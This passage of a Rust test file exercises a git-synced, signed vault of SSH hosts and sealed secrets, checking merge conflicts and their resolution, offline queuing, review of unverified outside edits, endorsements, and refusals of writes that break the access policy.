            Endorsed::Refused(r) => panic!("endorse refused: {r:?}"),
        }
    }

    /// One outside commit (a forge web edit, no manifest) writing `files` on the remote's main.
    pub fn outside_files(
        w: &Where,
        rt: &tokio::runtime::Handle,
        files: &[(&str, Vec<u8>)],
    ) -> ChangeId {
        let d = TempDir::new().unwrap();
        let root = d.path().join("c");
        let r = remote(w, "priya", rt);
        let mut s = git_store(r.clone_into(&root).unwrap());
        let tip = s.get_ref(INCOMING).unwrap().unwrap();
        s.fast_forward(&tip).unwrap();
        for (rel, bytes) in files {
            let abs = root.join(rel);
            std::fs::create_dir_all(abs.parent().unwrap()).unwrap();
            std::fs::write(abs, bytes).unwrap();
        }
        let paths: Vec<PathBuf> = files.iter().map(|(p, _)| PathBuf::from(p)).collect();
        let u = s.commit(&paths, "web edit", None).unwrap();
        assert_eq!(r.push(&s, &u, None).unwrap(), PushOutcome::Pushed);
        u
    }

    /// `p` writes `rel` as one signed change made by hand (no Vault API writes vault.toml).
    pub fn signed_change(p: &Peer, rel: &str, bytes: &[u8], summary: &str) {
        std::fs::write(p.root.join(rel), bytes).unwrap();
        let repo = git2::Repository::open(&p.root).unwrap();
        let head = repo.head().unwrap().peel_to_commit().unwrap();
        let mut idx = repo.index().unwrap();
        idx.add_path(Path::new(rel)).unwrap();
        idx.write().unwrap();
        let tree = repo.find_tree(idx.write_tree().unwrap()).unwrap();
        let m = Manifest {
            format: 1,
            kind: Kind::Change,
            vault: p.vault.id(),
            person: p.dev.ks.person(),
            device: p.dev.ks.device(),
            time: 1,
            summary: summary.into(),
            parents: vec![head.id().to_string()],
            files: vec![FileHash {
                path: rel.into(),
                sha256: Some(hex(bytes)),
            }],
            endorses: None,
        };
        let s = Signed::sign(m, &*p.dev.ks).unwrap();
        let sig = git2::Signature::now("t", "t@localhost").unwrap();
        repo.commit(
            Some("HEAD"),
            &sig,
            &sig,
            &embed(summary, &s),
            &tree,
            &[&head],
        )
        .unwrap();
    }

    /// `p` writes (or with None removes) several files as one signed change made by hand.
    pub fn signed_files(p: &Peer, files: &[(&str, Option<Vec<u8>>)], summary: &str) {
        signed_files_as(&p.root, p.vault.id(), &p.dev, files, summary);
    }

    /// `signed_files` in the clone at `root`, signed by `dev` (who may not have a clone).
    pub fn signed_files_as(
        root: &Path,
        vault: EntityId,
        dev: &Dev,
        files: &[(&str, Option<Vec<u8>>)],
        summary: &str,
    ) {
        let p = (root, vault, dev);
        let repo = git2::Repository::open(p.0).unwrap();
        let head = repo.head().unwrap().peel_to_commit().unwrap();
        let mut idx = repo.index().unwrap();
        let mut hashes = vec![];
        for (rel, bytes) in files {
            let abs = p.0.join(rel);
            match bytes {
                Some(b) => {
                    std::fs::create_dir_all(abs.parent().unwrap()).unwrap();
                    std::fs::write(&abs, b).unwrap();
                    idx.add_path(Path::new(rel)).unwrap();
                }
                None => {
                    std::fs::remove_file(&abs).unwrap();
                    idx.remove_path(Path::new(rel)).unwrap();
                }
            }
            hashes.push(FileHash {
                path: (*rel).into(),
                sha256: bytes.as_deref().map(hex),
            });
        }
        idx.write().unwrap();
        let tree = repo.find_tree(idx.write_tree().unwrap()).unwrap();
        let m = Manifest {
            format: 1,
            kind: Kind::Change,
            vault: p.1,
            person: p.2.ks.person(),
            device: p.2.ks.device(),
            time: 1,
            summary: summary.into(),
            parents: vec![head.id().to_string()],
            files: hashes,
            endorses: None,
        };
        let s = Signed::sign(m, &*p.2.ks).unwrap();
        let sig = git2::Signature::now("t", "t@localhost").unwrap();
        repo.commit(
            Some("HEAD"),
            &sig,
            &sig,
            &embed(summary, &s),
            &tree,
            &[&head],
        )
        .unwrap();
    }

    fn hex(b: &[u8]) -> String {
        Sha256::digest(b)
            .iter()
            .map(|x| format!("{x:02x}"))
            .collect()
    }

    fn no_markers(root: &Path) {
        for e in walkdir(root) {
            let t = std::fs::read(&e).unwrap();
            let t = String::from_utf8_lossy(&t);
            assert!(!t.contains("<<<<<<<") && !t.contains(">>>>>>>"), "{e:?}");
        }
    }

    fn walkdir(root: &Path) -> Vec<PathBuf> {
        let mut out = vec![];
        for e in std::fs::read_dir(root).unwrap() {
            let p = e.unwrap().path();
            if p.file_name().is_some_and(|n| n == ".git") {
                continue;
            }
            if p.is_dir() {
                out.extend(walkdir(&p));
            } else {
                out.push(p);
            }
        }
        out
    }

    // --- scenarios ---

    /// Concurrent edits: separate fields merge; one field edited on both sides is a conflict
    /// that keeps the team's version (theirs), saves mine, and Priya's device verifies the merge.
    /// Returns the pair with Marco holding one conflict on Web's hostname.
    pub fn concurrent(w: &Where, rt: &tokio::runtime::Handle) -> (Peer, Peer) {
        let (mut priya, mut marco) = team(w, rt);
        priya.edit("Db", |h| h.port = Some(2222));
        priya.edit("Web", |h| h.hostname = "priya-web.example.com".into());
        marco.edit("Db", |h| h.username = Some("marco".into()));
        marco.edit("Web", |h| h.hostname = "marco-web.example.com".into());
        let p_edits = priya.vault.store().unwrap().head().unwrap().unwrap();
        let o = priya.sync();
        assert_eq!(
            (o.state.clone(), o.pushed),
            (SyncState::UpToDate, 2),
            "{o:?}"
        );

        let o = marco.sync();
        let web = "hosts/prod/web.toml".to_string();
        assert_eq!(
            o.state,
            SyncState::Conflicts {
                paths: vec![web.clone()]
            },
            "{o:?}"
        );
        assert!(o.unverified.is_empty(), "{o:?}");
        assert!(o.applied.contains(&p_edits));
        assert_eq!(o.conflicts, vec![web.clone()]);
        assert_eq!(o.pushed, 3, "two edits and the merge");
        let db = marco.host("Db");
        assert_eq!(
            (db.port, db.username.as_deref()),
            (Some(2222), Some("marco"))
        );
        assert_eq!(
            marco.host("Web").hostname,
            "priya-web.example.com",
            "theirs kept"
        );
        no_markers(&marco.root);
        let pending = pending_conflicts(&marco.conflicts).unwrap();
        assert_eq!(pending.len(), 1);
        assert_eq!(pending[0].path, web);
        assert_eq!(pending[0].fields.len(), 1);
        assert_eq!(pending[0].fields[0].key_path, vec!["hostname".to_string()]);

        // Priya's device verifies Marco's merge (it is what merge3 gives, plus his own path).
        let marco_head = marco.head();
        let o = priya.sync();
        assert_eq!(o.state, SyncState::UpToDate, "{o:?}");
        assert!(o.unverified.is_empty(), "{o:?}");
        assert!(o.applied.contains(&marco_head));
        assert_eq!(priya.head(), marco_head);
        let db = priya.host("Db");
        assert_eq!(
            (db.port, db.username.as_deref()),
            (Some(2222), Some("marco"))
        );
        assert_eq!(priya.host("Web").hostname, "priya-web.example.com");
        (priya, marco)
    }

    pub fn two_members_concurrent_edits_merge_or_conflict(w: Where, rt: tokio::runtime::Handle) {
        let (mut priya, mut marco) = concurrent(&w, &rt);
        // Marco re-edits the conflicted file before resolving, and it conflicts again: both of
        // his local versions are kept.
        let web = "hosts/prod/web.toml";
        marco.edit("Web", |h| h.hostname = "marco-web-2.example.com".into());
        priya.edit("Web", |h| h.hostname = "priya-web-2.example.com".into());
        assert_eq!(priya.sync().pushed, 1);
        let o = marco.sync();
        assert_eq!(o.conflicts, vec![web.to_string()], "{o:?}");
        assert_eq!(marco.host("Web").hostname, "priya-web-2.example.com");
        let (mine, earlier) = saved_versions(&marco.conflicts, web);
        assert!(mine.contains("marco-web-2.example.com"), "{mine}");
        assert_eq!(earlier.len(), 1);
        assert!(earlier[0].contains("marco-web.example.com"), "{earlier:?}");
        let pending = pending_conflicts(&marco.conflicts).unwrap();
        assert_eq!(pending.len(), 1);
        let f = &pending[0].fields[0];
        let s = |v: &Option<toml::Value>| v.as_ref().and_then(|v| v.as_str().map(str::to_owned));
        assert_eq!(s(&f.mine).as_deref(), Some("marco-web-2.example.com"));
        assert_eq!(s(&f.theirs).as_deref(), Some("priya-web-2.example.com"));

        // The flyover's view: every field, the earlier local version, and who wrote each side.
        let d = conflict_detail(
            &marco.root,
            Some(marco.vault.store().unwrap()),
            &marco.conflicts,
            web,
        )
        .unwrap();
        assert!(!d.whole_file);
        let host = d.rows.iter().find(|r| r.key == ["hostname"]).unwrap();
        assert_eq!(host.took, Took::Choose);
        assert_eq!(
            (host.mine.as_deref(), host.theirs.as_deref()),
            (
                Some("marco-web-2.example.com"),
                Some("priya-web-2.example.com")
            )
        );
        assert!(d
            .rows
            .iter()
            .any(|r| r.key == ["label"] && r.took == Took::Same));
        assert_eq!(d.earlier.len(), 1, "the earlier local version is exposed");
        assert_eq!(d.earlier_dropped, 0);
        assert!(
            d.earlier[0]
                .fields
                .contains(&(vec!["hostname".into()], "marco-web.example.com".into())),
            "{:?}",
            d.earlier[0].fields
        );
        let st = marco.vault.store().unwrap();
        let view = TeamView::new(st, &marco.trust);
        let theirs = d.theirs_changes.first().expect("Priya's change");
        assert_eq!(
            view.signer(st, theirs).unwrap().map(|s| s.person),
            Ok(name_of(&priya))
        );
        let mine = d.mine_change.as_ref().expect("Marco's own edit");
        assert!(st
            .read_at(mine, web)
            .unwrap()
            .unwrap()
            .windows(10)
            .any(|w| w == b"marco-web-"));
        assert!(
            d.earlier[0].change.is_some(),
            "the earlier version's change is found"
        );
        // A resolve against what was shown: the preview is what resolve writes.
        let choice = [(vec!["hostname".to_string()], Choice::Mine)];
        let want = d.preview(&choice).unwrap().unwrap();
        resolve(&mut marco.vault, &marco.conflicts, web, &choice).unwrap();
        assert_eq!(
            std::fs::read(marco.root.join(web)).unwrap(),
            want,
            "preview matches the resolve"
        );
    }

    /// I-A: a sealed reference that merged in from the other side is never restored from this
    /// device's history. Priya deletes staging host Y with its sealed value S (readers: admins).
    /// Marco, an editor of prod/ only, then points prod's Db at S (allowed: S is gone) and changes
    /// Db's address. Cara, an admin who still has S, edits Db's address too and resolves the
    /// conflict: restoring S would re-seal it for Db's readers, Marco among them. Refused instead,
    /// with nothing written.
    pub fn a_resolve_never_restores_a_sealed_value_the_other_side_pointed_at(
        w: Where,
        rt: tokio::runtime::Handle,
    ) {
        let (mut priya, mut marco) = team(&w, &rt);
        let c = dev("cara-laptop");
        let mut m = member_of(&c.ks, &priya.dev.ks);
        m.role = Role::Admin;
        priya.vault.put_members(&m).unwrap();
        assert_eq!(priya.sync().state, SyncState::UpToDate);
        let (mut cara, err) = join(&w, "marco", c, &rt);
        assert!(err.is_none(), "{err:?}");
        let admins = [
            priya.dev.ks.device_recipient(),
            cara.dev.ks.device_recipient(),
        ];
        let staging = FolderPath::new(vec!["staging".into()]).unwrap();
        let (y, s) = priya
            .vault
            .batch(
                |_| "add Y".to_string(),
                |v| {
                    let (s, _) = v.put_secret(SecretString::from("y-password"), &admins)?;
                    let mut y = host("Y");
                    y.env.insert(
                        "PW".into(),
                        hopkeel_core::model::EnvValue::Sealed { sealed: s },
                    );
                    let id = y.id;
                    v.put_host(&staging, y)?;
                    Ok((id, s))
                },
            )
            .unwrap();
        assert_eq!(priya.send().state, SyncState::UpToDate);
        let _ = cara.sync();
        let _ = marco.sync();
        let rel = format!("secrets/{s}.age");
        let mks = marco.dev.ks.clone();
        let marco_opens = |p: &Peer| {
            std::fs::read(p.root.join(&rel)).is_ok_and(|b| {
                hopkeel_core::crypto::secrets::open(&b, mks.device_identity()).is_ok()
            })
        };
        assert!(
            cara.root.join(&rel).exists() && !marco_opens(&cara),
            "S is not Marco's"
        );
        priya.vault.delete_hosts(&[y]).unwrap();
        assert_eq!(priya.sync().pushed, 1);
        let _ = marco.sync();
        assert!(!marco.root.join(&rel).exists());
        let db = "hosts/prod/db.toml";
        let text = std::fs::read_to_string(marco.root.join(db)).unwrap();
        let text = format!(
            "{}\n[env.FOO]\nsealed = \"{s}\"\n",
            text.replace("db.example.com", "marco-db.example.com")
        );
        signed_change(&marco, db, text.as_bytes(), "host: point Db at S");
        let o = marco.sync();
        assert_eq!(
            (o.state.clone(), o.pushed),
            (SyncState::UpToDate, 1),
            "{o:?}"
        );

        cara.edit("Db", |h| h.hostname = "cara-db.example.com".into());
        let o = cara.sync();
        assert_eq!(o.conflicts, vec![db.to_string()], "{o:?}");
        assert!(!cara.root.join(&rel).exists(), "the delete came in");
        let before = cara.head();
        let r = resolve_checked(
            &mut cara.vault,
            &cara.conflicts,
            db,
            &[(vec!["hostname".into()], Choice::Mine)],
            None,
        )
        .unwrap();
        assert_eq!(
            r,
            Resolved::Refused(Refusal {
                key: vec!["env".into(), "FOO".into(), "sealed".into()],
                message: "This password's sealed value is gone; choose the other side or remove it"
                    .into(),
            })
        );
        assert_eq!(cara.head(), before, "nothing written");
        assert!(!cara.root.join(&rel).exists(), "S is never brought back");
        assert!(!marco_opens(&cara));
    }

    /// I-B: keeping a host brings back its sealed value, which this device must re-seal; when it
    /// can't open it, the resolve is refused with the real reason, nothing is written and the
    /// conflict stays.
    pub fn a_restored_value_this_device_cannot_open_is_refused_with_why(
        w: Where,
        rt: tokio::runtime::Handle,
    ) {
        let (mut priya, _marco) = team(&w, &rt);
        let c = dev("cara-laptop");
        let mut m = member_of(&c.ks, &priya.dev.ks);
        m.role = Role::Admin;
        priya.vault.put_members(&m).unwrap();
        assert_eq!(priya.sync().state, SyncState::UpToDate);
        let (mut cara, err) = join(&w, "marco", c, &rt);
        assert!(err.is_none(), "{err:?}");
        let readers = [priya.dev.ks.device_recipient()];
        let (z, s) = priya
            .vault
            .batch(
                |_| "add Z".to_string(),
                |v| {
                    let (s, _) = v.put_secret(SecretString::from("z-password"), &readers)?;
                    let mut z = host("Z");
                    z.env.insert(
                        "PW".into(),
                        hopkeel_core::model::EnvValue::Sealed { sealed: s },
                    );
                    let id = z.id;
                    v.put_host(&prod(), z)?;
                    Ok((id, s))
                },
            )
            .unwrap();
        // Then its sealed file is replaced by one only a stranger opens (signed by Priya: nothing
        // checks who a blob is sealed to).
        let stranger = dev("stranger-laptop");
        let blob = hopkeel_core::crypto::secrets::seal(
            &secrecy::SecretSlice::from(b"z-password".to_vec()),
            &[stranger.ks.device_recipient()],
        )
        .unwrap();
        signed_change(&priya, &format!("secrets/{s}.age"), &blob, "secret: reseal");
        priya.vault = Vault::open(&priya.root, Some(priya.dev.ks.clone())).unwrap();
        assert_eq!(priya.send().state, SyncState::UpToDate);
        let _ = cara.sync();
        priya.vault.delete_hosts(&[z]).unwrap();
        let _ = priya.send();
        cara.edit("Z", |h| h.hostname = "cara-z.example.com".into());
        let path = "hosts/prod/z.toml";
        assert_eq!(cara.sync().conflicts, vec![path.to_string()]);
        let before = cara.head();
        let r = resolve_checked(
            &mut cara.vault,
            &cara.conflicts,
            path,
            &[(vec![], Choice::Mine)],
            None,
        )
        .unwrap();
        let Resolved::Refused(r) = r else {
            panic!("refused: {r:?}")
        };
        assert_eq!(r.key, vec!["env".to_string(), "PW".into(), "sealed".into()]);
        assert!(
            r.message
                .starts_with("This password's sealed value can't be brought back: "),
            "{r:?}"
        );
        assert_eq!(cara.head(), before, "nothing written");
        assert!(
            !cara.root.join(path).exists(),
            "the working tree is as it was"
        );
        assert_eq!(
            pending_conflicts(&cara.conflicts).unwrap().len(),
            1,
            "still pending"
        );
    }

    /// M-b: the write check judges as the verifier does: under the policy at HEAD, never one the
    /// working tree holds; and a device the policy doesn't know may write nothing.
    pub fn the_write_check_judges_by_heads_policy_and_known_devices(
        w: Where,
        rt: tokio::runtime::Handle,
    ) {
        let (mut priya, mut marco) = team(&w, &rt);
        let staging = FolderPath::new(vec!["staging".into()]).unwrap();
        let (p1, p2, stg) = (host("P1"), host("P2"), host("Stg"));
        let ids = (p1.id, p2.id, stg.id);
        priya.vault.put_host(&prod(), p1).unwrap();
        priya.vault.put_host(&prod(), p2).unwrap();
        priya.vault.put_host(&staging, stg).unwrap();
        let _ = priya.sync();
        let _ = marco.sync();
        priya.edit("Db", |h| h.jump = Some(vec![ids.0]));
        marco.edit("Db", |h| h.jump = Some(vec![ids.1]));
        let _ = priya.sync();
        let db = "hosts/prod/db.toml";
        assert_eq!(marco.sync().conflicts, vec![db.to_string()]);
        // The working tree grants Marco staging/; nobody committed it.
        let access = marco.root.join(".hopkeel/access.toml");
        let text = std::fs::read_to_string(&access).unwrap();
        let grant = format!(
            "{text}\n[[grant]]\nperson = \"{}\"\narea = \"staging/\"\nlevel = \"editor\"\n",
            marco.dev.ks.person()
        );
        std::fs::write(&access, grant).unwrap();
        marco.vault = Vault::open(&marco.root, Some(marco.dev.ks.clone())).unwrap();
        let jump = toml::Value::Array(vec![toml::Value::String(ids.2.to_string())]);
        let before = marco.head();
        let r = resolve_checked(
            &mut marco.vault,
            &marco.conflicts,
            db,
            &[(vec!["jump".into()], Choice::Edit(jump))],
            None,
        )
        .unwrap();
        let Resolved::Refused(r) = r else {
            panic!("refused under HEAD's policy: {r:?}")
        };
        assert_eq!(r.key, vec!["jump".to_string()]);
        assert_eq!(marco.head(), before);
        std::fs::write(&access, text).unwrap();

        // A device the policy at HEAD doesn't know may write nothing.
        let stranger = dev("stranger-laptop");
        marco.vault = Vault::open(&marco.root, Some(stranger.ks.clone())).unwrap();
        let r = resolve_checked(
            &mut marco.vault,
            &marco.conflicts,
            db,
            &[(vec!["jump".into()], Choice::Mine)],
            None,
        )
        .unwrap();
        assert!(matches!(r, Resolved::Refused(_)), "{r:?}");
        assert_eq!(marco.head(), before);
    }

    /// M-b: a resolve that leaves the file byte-identical to HEAD (Theirs on a whole-file
    /// conflict) is never refused by the write check, even for a device the policy doesn't know.
    pub fn a_resolve_that_changes_nothing_is_not_refused_by_the_write_check(
        w: Where,
        rt: tokio::runtime::Handle,
    ) {
        let (mut priya, mut marco) = team(&w, &rt);
        priya.edit("Db", |h| h.hostname = "priya-db.example.com".into());
        let _ = priya.sync();
        let db_id = marco.host("Db").id;
        marco.vault.delete_hosts(&[db_id]).unwrap();
        let db = "hosts/prod/db.toml";
        assert_eq!(marco.sync().conflicts, vec![db.to_string()]);
        let stranger = dev("stranger-laptop");
        marco.vault = Vault::open(&marco.root, Some(stranger.ks.clone())).unwrap();
        let r = resolve_checked(
            &mut marco.vault,
            &marco.conflicts,
            db,
            &[(vec![], Choice::Theirs)],
            None,
        );
        assert!(!matches!(r, Ok(Resolved::Refused(_))), "{r:?}");
    }

    /// The newest saved local version and the earlier ones, from the conflict file.
    fn saved_versions(dir: &Path, path: &str) -> (String, Vec<String>) {
        let text = std::fs::read_to_string(dir.join(format!("{path}.toml"))).unwrap();
        let t: toml::Table = text.parse().unwrap();
        let dec = |v: &toml::Value| {
            let b = data_encoding::BASE64
                .decode(v.as_str().unwrap().as_bytes())
                .unwrap();
            String::from_utf8(b).unwrap()
        };
        let earlier = t
            .get("earlier_mine")
            .and_then(|e| e.as_array())
            .map(|a| a.iter().map(|e| dec(&e["bytes"])).collect())
            .unwrap_or_default();
        (dec(&t["mine"]), earlier)
    }

    pub fn resolve_writes_choice_and_syncs(w: Where, rt: tokio::runtime::Handle) {
        let (mut priya, mut marco) = concurrent(&w, &rt);
        let path = "hosts/prod/web.toml";
        // Pending conflicts stay the state in later rounds, until resolved.
        let o = marco.sync();
        assert_eq!(
            o.state,
            SyncState::Conflicts {
                paths: vec![path.into()]
            },
            "{o:?}"
        );
        assert!(o.conflicts.is_empty(), "none new this round");
        // A whole-file choice is refused for a field conflict; a missing choice too.
        assert!(resolve(&mut marco.vault, &marco.conflicts, path, &[]).is_err());
        resolve(
            &mut marco.vault,
            &marco.conflicts,
            path,
            &[(vec!["hostname".into()], Choice::Mine)],
        )
        .unwrap();
        assert!(pending_conflicts(&marco.conflicts).unwrap().is_empty());
        assert_eq!(marco.host("Web").hostname, "marco-web.example.com");
        let o = marco.sync();
        assert_eq!(
            (o.state.clone(), o.pushed),
            (SyncState::UpToDate, 1),
            "{o:?}"
        );
        let o = priya.sync();
        assert_eq!(o.state, SyncState::UpToDate, "{o:?}");
        assert!(o.unverified.is_empty());
        assert_eq!(priya.host("Web").hostname, "marco-web.example.com");
        // Resolving again: nothing is pending.
        assert!(matches!(
            resolve(&mut marco.vault, &marco.conflicts, path, &[]),
            Err(CoreError::NotFound(_))
        ));
    }

    pub fn offline_edits_queue_and_push_later(w: Where, rt: tokio::runtime::Handle) {
        let (mut priya, mut marco) = team(&w, &rt);
        let online = std::mem::replace(
            &mut marco.remote,
            match &w {
                Where::Bare(p) => remote(&Where::Bare(p.with_extension("gone")), "marco", &rt),
                // Nothing listens on the discard port.
                Where::Gitea => GitRemote::new(TransportCtx {
                    url: RemoteUrl::parse("https://127.0.0.1:9/priya/vault.git").unwrap(),
                    ssh: None,
                    https: Some(HttpsCtx {
                        ca_pem: Some(ca_pem()),
                        cred: Credential::Token {
                            user: "marco".into(),
                            token: token("marco"),
                        },
                    }),
                    rt: rt.clone(),
                }),
            },
        );
        marco.vault.put_host(&prod(), host("Cache")).unwrap();
        marco.edit("Db", |h| h.port = Some(2200));
        let o = marco.sync();
        assert_eq!(o.state, SyncState::Offline { queued: 2 }, "{o:?}");
        let o = marco.sync();
        assert_eq!(o.state, SyncState::Offline { queued: 2 }, "{o:?}");
        marco.remote = online;
        let o = marco.sync();
        assert_eq!(
            (o.state.clone(), o.pushed),
            (SyncState::UpToDate, 2),
            "{o:?}"
        );
        let o = priya.sync();
        assert_eq!(o.state, SyncState::UpToDate, "{o:?}");
        assert!(priya.has_host("Cache"));
        assert_eq!(priya.host("Db").port, Some(2200));
        // The remote moves between the push's check and its send: PushFailed, retried next round.
        priya.edit("Web", |h| h.port = Some(2));
        let (proot, pw, prt) = (priya.root.clone(), w.clone(), rt.clone());
        let fired = Arc::new(std::sync::atomic::AtomicBool::new(false));
        marco.remote = remote(&w, "marco", &rt).before_push(move || {
            if !fired.swap(true, Ordering::SeqCst) {
                let s = GitStore::open(&proot).unwrap();
                let h = s.head().unwrap().unwrap();
                let r = remote(&pw, "priya", &prt);
                assert_eq!(r.push(&s, &h, None).unwrap(), PushOutcome::Pushed);
            }
        });
        marco.edit("Db", |h| h.port = Some(2300));
        let o = marco.sync();
        assert_eq!(
            o.state,
            SyncState::PushFailed("remote ahead".into()),
            "{o:?}"
        );
        assert_eq!(o.pushed, 0);
        let o = marco.sync();
        assert_eq!(
            (o.state.clone(), o.pushed),
            (SyncState::UpToDate, 2),
            "{o:?}"
        );
        assert_eq!(marco.host("Web").port, Some(2));
        // A stray local commit that is not this device's signed change is never pushed.
        let tip = marco.head();
        let mut g = GitStore::open(&marco.root).unwrap();
        let stray = write_commit(&mut g, &marco.root, "stray.txt", b"x");
        let o = marco.sync();
        assert_eq!(
            o.state,
            SyncState::LocalChangesRefused {
                count: 1,
                reason: "Your local changes did not verify".into()
            },
            "{o:?}"
        );
        assert!(o.unverified.is_empty(), "incoming is fine");
        assert_eq!((o.pushed, marco.remote_tip()), (0, Some(tip)));
        assert_eq!(marco.head(), stray, "kept locally");
    }

    pub fn unverified_incoming_is_held_and_own_edits_wait(w: Where, rt: tokio::runtime::Handle) {
        let (_priya, mut marco) = team(&w, &rt);
        let u = outside_edit(&w, &rt);
        let before = marco.head();
        let o = marco.sync();
        assert_eq!(
            o.state,
            SyncState::WaitingForReview { unverified: 1 },
            "{o:?}"
        );
        assert_eq!(o.unverified, vec![(u.clone(), Reason::NoManifest)]);
        assert!(o.applied.is_empty());
        assert_eq!(marco.head(), before);
        assert_eq!(marco.host("Web").hostname, "web.example.com", "not applied");
        // Own edits wait: never pushed on top of what is not verified.
        marco.edit("Db", |h| h.port = Some(2201));
        let o = marco.sync();
        assert_eq!(
            o.state,
            SyncState::WaitingForReview { unverified: 1 },
            "{o:?}"
        );
        assert_eq!(o.pushed, 0);
        assert_eq!(marco.remote_tip(), Some(u));
        assert_eq!(marco.host("Db").port, Some(2201), "the local edit is kept");
        // A file over the size cap is refused from its header, before anything inflates it.
        let big = outside(&w, &rt, "hosts/prod/big.toml", |_| {
            vec![b' '; (4 << 20) + 1]
        });
        let o = marco.sync();
        assert_eq!(
            o.state,
            SyncState::WaitingForReview { unverified: 1 },
            "{o:?}"
        );
        assert_eq!(
            o.unverified,
            vec![(
                big,
                Reason::TooLarge {
                    path: "hosts/prod/big.toml".into()
                }
            )]
        );
        assert!(!marco.root.join("hosts/prod/big.toml").exists());
    }

    pub fn accept_for_me_then_push_keeps_others_unverified_until_endorse(
        w: Where,
        rt: tokio::runtime::Handle,
    ) {
        let (mut priya, mut marco) = team(&w, &rt);
        let u = outside_edit(&w, &rt);
        priya.edit("Db", |h| h.port = Some(2022));
        let o = priya.sync();
        assert_eq!(
            o.state,
            SyncState::WaitingForReview { unverified: 1 },
            "{o:?}"
        );
        accept(&mut priya.trust, &u);
        let o = priya.sync();
        assert_eq!(o.state, SyncState::UpToDate, "{o:?}");
        assert!(o.applied.contains(&u));
        assert_eq!(
            o.pushed, 2,
            "her edit and the merge onto the accepted change"
        );
        assert_eq!(priya.host("Web").hostname, "forge.example.com");

        // Marco did not accept it: U and the merge built on it stay unverified for him; her edit
        // (on the trusted base) verifies and is applied.
        let o = marco.sync();
        assert_eq!(
            o.state,
            SyncState::WaitingForReview { unverified: 2 },
            "{o:?}"
        );
        assert!(o.unverified.contains(&(u.clone(), Reason::NoManifest)));
        assert!(o
            .unverified
            .contains(&(priya.head(), Reason::UntrustedParent)));
        assert_eq!(marco.host("Web").hostname, "web.example.com");
        assert_eq!(marco.host("Db").port, Some(2022));

        // Priya endorses it: now Marco verifies all of it.
        endorse(&mut priya, &u);
        let o = priya.sync();
        assert_eq!(
            (o.state.clone(), o.pushed),
            (SyncState::UpToDate, 1),
            "{o:?}"
        );
        let o = marco.sync();
        assert_eq!(o.state, SyncState::UpToDate, "{o:?}");
        assert!(o.unverified.is_empty());
        assert!(o.applied.contains(&u));
        assert_eq!(marco.host("Web").hostname, "forge.example.com");
        assert_eq!(marco.host("Db").port, Some(2022));
    }

    /// Accepting is device-local: the trusted head moves to U here, nothing is committed or
    /// pushed, and U stays unverified for everyone else.
    pub fn accept_is_local_and_moves_trusted_head(w: Where, rt: tokio::runtime::Handle) {
        let (mut priya, mut marco) = team(&w, &rt);
        let u = outside_edit(&w, &rt);
        let o = marco.sync();
        assert_eq!(
            o.state,
            SyncState::WaitingForReview { unverified: 1 },
            "{o:?}"
        );
        assert_eq!(
            review::pending(&marco.vault, &marco.trust).unwrap(),
            vec![(u.clone(), Reason::NoManifest)]
        );
        let before = marco.head();
        let _ = review::accept_change(
            &mut marco.vault,
            &mut marco.trust,
            &u,
            &*marco.dev.ks,
            &marco.conflicts,
        )
        .unwrap();
        assert_eq!(marco.trust.trusted_head.as_ref(), Some(&u));
        assert!(marco.trust.accepted.contains(&u));
        assert_eq!(marco.head(), u, "fast-forwarded to U, no commit of its own");
        assert_eq!(marco.store_range_len(&before), 1);
        assert_eq!(marco.host("Web").hostname, "forge.example.com");
        assert_eq!(marco.remote_tip(), Some(u.clone()), "nothing pushed");
        assert!(review::pending(&marco.vault, &marco.trust)
            .unwrap()
            .is_empty());
        // The next real round has nothing to push and nothing waiting.
        let o = marco.sync();
        assert_eq!((o.state, o.pushed), (SyncState::UpToDate, 0));
        // Priya did not accept it.
        let o = priya.sync();
        assert_eq!(
            o.state,
            SyncState::WaitingForReview { unverified: 1 },
            "{o:?}"
        );
    }

    /// Marco edits prod/ only: an endorse of a snippet or an access change is refused in core
    /// with the reason, and nothing changes on his device.
    pub fn endorse_refused_for_viewer_with_reason(w: Where, rt: tokio::runtime::Handle) {
        let (_priya, mut marco) = team(&w, &rt);
        let snip = outside_files(
            &w,
            &rt,
            &[("snippets/rotate-logs.toml", b"body = \"x\"\n".to_vec())],
        );
        let _ = marco.sync();
        let name = marco.dev.ks.device_name().to_owned();
        let want = Reason::OutsideGrants {
            person: name,
            path: "snippets/rotate-logs.toml".into(),
        };
        assert_eq!(
            review::endorse_check(&marco.vault, &marco.trust, &snip, &*marco.dev.ks).unwrap(),
            Some(want.clone())
        );
        let (head, trust) = (marco.head(), marco.trust.clone());
        let r = review::endorse(
            &mut marco.vault,
            &mut marco.trust,
            &snip,
            &*marco.dev.ks,
            &marco.conflicts,
        )
        .unwrap();
        assert_eq!(r, Endorsed::Refused(want));
        assert_eq!(
            (marco.head(), &marco.trust),
            (head, &trust),
            "nothing changed"
        );

        // A change he couldn't have written: an access change (admins only).
        let access = outside(&w, &rt, ".hopkeel/access.toml", |t| {
            String::from_utf8(t.unwrap())
                .unwrap()
                .replace("editor", "none")
                .into_bytes()
        });
        let _ = marco.sync();
        assert_eq!(
            review::endorse_check(&marco.vault, &marco.trust, &access, &*marco.dev.ks).unwrap(),
            Some(Reason::PolicyByNonAdmin)
        );
    }

    /// Priya endorses without accepting first: U is applied here, the empty endorse change is
    /// pushed, and Marco verifies both.
    pub fn endorse_commit_passes_peers_verification(w: Where, rt: tokio::runtime::Handle) {
        let (mut priya, mut marco) = team(&w, &rt);
        let u = outside_edit(&w, &rt);
        let _ = priya.sync();
        let _ = marco.sync();
        assert_eq!(
            review::endorse_check(&priya.vault, &priya.trust, &u, &*priya.dev.ks).unwrap(),
            None
        );
        // Not applied here yet: the endorse applies it from the last fetch, with no network, and
        // hands back that local round.
        let made = review::endorse(
            &mut priya.vault,
            &mut priya.trust,
            &u,
            &*priya.dev.ks,
            &priya.conflicts,
        )
        .unwrap();
        let Endorsed::Made {
            id: e,
            applied: Some(local),
        } = made
        else {
            panic!("{made:?}")
        };
        assert!(local.applied.contains(&u), "{local:?}");
        assert_eq!(local.pushed, 0, "nothing pushed by the endorse itself");
        let st = priya.vault.store().unwrap();
        assert_eq!(st.parents(&e).unwrap(), vec![u.clone()]);
        assert!(st.changed_paths(Some(&u), &e).unwrap().is_empty());
        assert!(priya.trust.accepted.contains(&u));
        let o = priya.sync();
        assert_eq!(
            (o.state.clone(), o.pushed),
            (SyncState::UpToDate, 1),
            "{o:?}"
        );
        let o = marco.sync();
        assert_eq!(o.state, SyncState::UpToDate, "{o:?}");
        assert!(o.applied.contains(&u) && o.applied.contains(&e));
        assert!(!marco.trust.accepted.contains(&u), "verified, not accepted");
